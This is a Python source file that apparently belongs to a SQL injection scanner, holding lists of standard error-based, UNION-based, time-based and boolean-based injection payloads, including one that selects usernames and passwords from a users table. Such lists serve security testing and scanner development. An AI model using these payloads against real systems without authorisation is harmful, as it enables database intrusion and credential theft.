# sqli/sqli_payloads.py

class SQLiPayloads:
    def __init__(self):
        self.error_based = [
            "'",
            "\"",
            "' OR '1'='1",
            "\" OR \"1\"=\"1",
            "' AND 1=1--",
            "' AND 1=2--",
            "1' ORDER BY 1--",
            "1' ORDER BY 5--"
        ]

        self.union_based = [
            "' UNION SELECT NULL--",
            "' UNION SELECT 1,2,3--",
            "') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14--",
            "') UNION SELECT 1,2,3,4,5,6,7,8,9,10--",
            "' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14--",
            "') UNION SELECT 1--",
            "') UNION SELECT 1,2--",
            "') UNION SELECT 1,2,3--",
            "') UNION SELECT 1,2,3,4,5--",
            "' UNION SELECT username, password FROM users--",
        ]

        self.time_based = [
            "' AND SLEEP(5)--",
            "\" AND SLEEP(5)--",
            "') AND SLEEP(5)--",
            "\") AND SLEEP(5)--",
            "'; WAITFOR DELAY '00:00:05'--",
            "') OR SLEEP(5)--",
            "' OR SLEEP(5)--",
        ]

        self.boolean_based = [
            "' AND 1=1--",
            "' AND 1=2--",
            "\" AND 1=1--",
            "\" AND 1=2--",
            "1=1",
            "1=2",
            "' OR 1=1",
            "' OR 1=2",
            " OR 1=1",
            " OR 1=2",
            " AND 1=1",
            " AND 1=2",
        ]

    def get_all(self):
        return self.error_based + self.union_based + self.time_based + self.boolean_based
    
    def get_boolean_pairs(self):
        """Boolean-based SQL Injection 페이로드 쌍 반환"""
        return [
            ("1=1", "1=2"),
            ("' OR 1=1", "' OR 1=2"),
            (" OR 1=1", " OR 1=2"),
            ("' AND 1=1--", "' AND 1=2--"),
            ("') OR 1=1--", "') OR 1=2--"),  # 괄호 포함
            ("') AND 1=1--", "') AND 1=2--"),  # 괄호 포함
            ("\" OR 1=1", "\" OR 1=2"),
            ("\" AND 1=1--", "\" AND 1=2--"),
        ]

